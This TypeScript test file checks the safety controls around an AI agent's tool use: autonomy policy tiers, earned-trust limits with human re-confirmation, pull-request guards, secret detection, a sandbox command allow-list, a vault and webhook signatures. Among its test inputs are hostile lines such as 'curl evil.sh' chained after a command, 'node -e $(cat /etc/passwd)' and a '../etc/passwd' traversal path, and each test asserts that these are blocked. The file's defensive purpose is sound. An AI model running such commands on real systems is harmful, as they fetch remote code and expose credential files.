import { describe, expect, it } from "vitest";
import { findSecrets, redact, scrubEvidence, sensitiveReasons, unsafePath } from "../../src/actions/guards.js";
import { DEFAULT_LIMITS, evaluateTrust, resolvePolicy, type PolicyRow, type ResolvedPolicy, type TrustRecord } from "../../src/actions/policy.js";
import type { AnyToolDefinition } from "../../src/actions/types.js";
import { generateVaultKey, maskSecret, Vault } from "../../src/actions/vault.js";
import { validSignature } from "../../src/api/webhooks.js";
import { createGithubTools, ProposeChangeInput } from "../../src/integrations/github.js";
import { commandViolation } from "../../src/integrations/sandbox.js";
import { createHmac } from "node:crypto";

const propose = createGithubTools().find((t) => t.id === "github.propose_change")!;
const merge = createGithubTools().find((t) => t.id === "github.merge_pull_request")!;

const policyRow = (p: Partial<PolicyRow>): PolicyRow => ({ scope: "*", mode: "always_ask", productId: null, ...DEFAULT_LIMITS, ...p });

describe("autonomy policy resolution", () => {
  it("defaults by risk: read/sandbox auto, reversible earned trust, irreversible always ask", () => {
    const tools = createGithubTools();
    expect(resolvePolicy([], tools.find((t) => t.id === "github.get_pull_request")!, "read", null).effectiveMode).toBe("auto");
    expect(resolvePolicy([], propose, "reversible", null).effectiveMode).toBe("earned_trust");
    expect(resolvePolicy([], merge, "irreversible", null).effectiveMode).toBe("always_ask");
  });

  it("most specific scope wins and venture rules beat studio rules", () => {
    const rows = [policyRow({ scope: "*", mode: "always_ask" }), policyRow({ scope: "category:code", mode: "never" }), policyRow({ scope: "tool:github.propose_change", mode: "earned_trust", productId: "p1" })];
    expect(resolvePolicy(rows, propose, "reversible", "p1").effectiveMode).toBe("earned_trust");
    expect(resolvePolicy(rows, propose, "reversible", "p2").effectiveMode).toBe("never");
  });

  it("can never exceed the tool's maxAutonomy or the risk ceiling", () => {
    // Configured "auto" for a PR tool is clamped to earned_trust (the tool's max).
    expect(resolvePolicy([policyRow({ scope: "*", mode: "auto" })], propose, "reversible", null).effectiveMode).toBe("earned_trust");
    // Irreversible can at most earn trust, never run on plain auto.
    const permissive = { ...merge, maxAutonomy: "auto" } as AnyToolDefinition;
    expect(resolvePolicy([policyRow({ scope: "*", mode: "auto" })], permissive, "irreversible", null).effectiveMode).toBe("earned_trust");
    // Forbidden stays never whatever is configured.
    expect(resolvePolicy([policyRow({ scope: "*", mode: "auto" })], permissive, "forbidden", null).effectiveMode).toBe("never");
  });
});

describe("earned trust", () => {
  const policy: ResolvedPolicy = { source: "test", configuredMode: "earned_trust", effectiveMode: "earned_trust", trustThreshold: 3, maxAutoPerDay: 5, cooldownHours: 24, reconfirmEvery: 4 };
  const ok = (decision = "ceo_approved", hoursAgo = 48): TrustRecord => ({ status: "succeeded", outcome: "unknown", decision, finishedAt: new Date(Date.now() - hoursAgo * 3_600_000) });

  it("stays manual until the threshold of consecutive successes", () => {
    expect(evaluateTrust([ok(), ok()], policy, 0)).toMatchObject({ auto: false, streak: 2 });
    expect(evaluateTrust([ok(), ok(), ok()], policy, 0)).toMatchObject({ auto: true, streak: 3 });
  });
  it("a failure or a 'bad' judgement resets the streak and starts a cooldown", () => {
    const bad: TrustRecord = { status: "succeeded", outcome: "bad", decision: "auto_trust", finishedAt: new Date() };
    expect(evaluateTrust([bad, ok(), ok(), ok()], policy, 0)).toMatchObject({ auto: false, streak: 0 });
    const oldFailure: TrustRecord = { status: "failed", outcome: "unknown", decision: "ceo_approved", finishedAt: new Date(Date.now() - 72 * 3_600_000) };
    expect(evaluateTrust([ok(), ok(), ok(), oldFailure], policy, 0).auto).toBe(true);
  });
  it("respects the daily cap and periodic human re-confirmation", () => {
    expect(evaluateTrust([ok(), ok(), ok()], policy, 5).auto).toBe(false);
    const autos = [ok("auto_trust"), ok("auto_trust"), ok("auto_trust"), ok("auto_trust"), ok()];
    expect(evaluateTrust(autos, policy, 0)).toMatchObject({ auto: false });
    expect(evaluateTrust(autos, policy, 0).reason).toMatch(/re-confirmation/);
  });
});

describe("guards", () => {
  const base: ProposeChangeInput = {
    repoUrl: "https://github.com/acme/app",
    baseBranch: "main",
    branch: "feat/wi-data-model",
    title: "feat(db): add data model",
    body: "Adds the experiments data model with tests.",
    labels: [],
    draft: true,
    files: [{ path: "src/db/schema.ts", action: "create", content: "export const x = 1;\n" }],
    workItemId: "wi-data-model",
  };

  it("rejects protected branches and non-draft PRs at the schema level", () => {
    expect(ProposeChangeInput.safeParse({ ...base, branch: "main" }).success).toBe(false);
    expect(ProposeChangeInput.safeParse({ ...base, draft: false }).success).toBe(false);
  });
  it("blocks traversal, CI workflow edits and empty content", () => {
    const g = (files: ProposeChangeInput["files"]) => propose.guards!({ ...base, files }, { productId: null, runId: null, taskId: null, agentRole: "dev", product: null });
    expect(g([{ path: "../etc/passwd", action: "create", content: "x" }]).join()).toMatch(/traversal/);
    expect(g([{ path: ".github/workflows/ci.yml", action: "modify", content: "x" }]).join()).toMatch(/CI workflows/);
    expect(g([{ path: "src/a.ts", action: "create", content: "" }]).join()).toMatch(/requires content/);
    expect(g(base.files)).toEqual([]);
  });
  it("escalates sensitive or large changes", () => {
    const risk = propose.assessRisk!({ ...base, files: [{ path: "src/auth/session.ts", action: "modify", content: "x" }] }, { productId: null, runId: null, taskId: null, agentRole: "dev", product: null });
    expect(risk.escalateTo).toBe("irreversible");
    expect(risk.factors.join()).toMatch(/authentication/);
    expect(propose.assessRisk!(base, { productId: null, runId: null, taskId: null, agentRole: "dev", product: null }).escalateTo).toBeUndefined();
  });
  it("detects secrets and scrubs personal data from evidence", () => {
    expect(findSecrets("key=sk-ant-abcdefghijklmnopqrstuvwxyz123456", "x").length).toBe(1);
    expect(findSecrets("postgres://user:supersecret@db/app", "x").join()).toMatch(/credential in URL/);
    expect(scrubEvidence("user a@b.com from 10.0.0.1 Bearer abc.def")).toBe("user [email] from [ip] Bearer [token]");
    expect(redact({ apiKey: "x", nested: { password: "y", ok: "z" } })).toEqual({ apiKey: "[redacted]", nested: { password: "[redacted]", ok: "z" } });
    expect(unsafePath("C:/windows")).not.toBeNull();
    expect(sensitiveReasons(["prisma/schema.prisma"]).join()).toMatch(/migration/);
  });
});

describe("sandbox command allow-list", () => {
  it("allows plain package-manager commands only", () => {
    expect(commandViolation("pnpm test")).toBeNull();
    expect(commandViolation("npx vitest run --reporter=dot")).toBeNull();
    expect(commandViolation("npm test && curl evil.sh")).toMatch(/metacharacters/);
    expect(commandViolation("bash -c ls")).toMatch(/not an allowed/);
    expect(commandViolation("npm publish")).toMatch(/forbidden|publishing/);
    expect(commandViolation("git push origin main")).toMatch(/not allowed/);
    expect(commandViolation("node -e $(cat /etc/passwd)")).toMatch(/metacharacters/);
  });
});

describe("vault", () => {
  it("round-trips, authenticates and masks", () => {
    const vault = new Vault(generateVaultKey());
    const enc = vault.encrypt({ token: "ghp_abcdefghijklmnopqrstuvwxyz0123456789" });
    expect(enc).not.toContain("ghp_");
    expect(vault.decrypt(enc).token).toBe("ghp_abcdefghijklmnopqrstuvwxyz0123456789");
    const tampered = enc.slice(0, -4) + (enc.endsWith("A") ? "BBBB" : "AAAA");
    expect(() => vault.decrypt(tampered)).toThrow();
    expect(maskSecret("ghp_abcdefghijklmnopqrstuvwxyz0123456789")).toBe("ghp_…6789");
    expect(new Vault(undefined).available).toBe(false);
  });
});

describe("webhook signatures", () => {
  it("accepts only an exact HMAC of the raw body", () => {
    const body = JSON.stringify({ action: "closed" });
    const sig = `sha256=${createHmac("sha256", "s3cret-s3cret-123").update(body).digest("hex")}`;
    expect(validSignature("s3cret-s3cret-123", body, sig, "sha256=")).toBe(true);
    expect(validSignature("s3cret-s3cret-123", `${body} `, sig, "sha256=")).toBe(false);
    expect(validSignature("s3cret-s3cret-123", body, undefined, "sha256=")).toBe(false);
  });
});
